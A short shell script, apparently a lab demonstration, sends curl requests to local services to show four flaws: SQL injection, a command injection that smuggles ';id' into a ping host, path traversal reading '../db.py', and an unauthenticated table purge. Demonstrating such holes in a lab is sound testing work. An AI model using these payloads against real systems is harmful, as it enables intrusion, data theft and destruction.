#!/bin/sh

# SQLi: return data from all devices, when only exists sensor-001
curl "http://127.0.0.1:5002/temp/x'%20OR%20'1'='1"

# Command injection: execute id on cmd
curl "http://127.0.0.1:5000/ping?host=127.0.0.1%3Bid"

# Path traversal: read source code, when it should read report.txt
curl "http://127.0.0.1:5002/export?file=../db.py"

# No auth: delete table without auth
curl -X DELETE http://127.0.0.1:5002/admin/purge
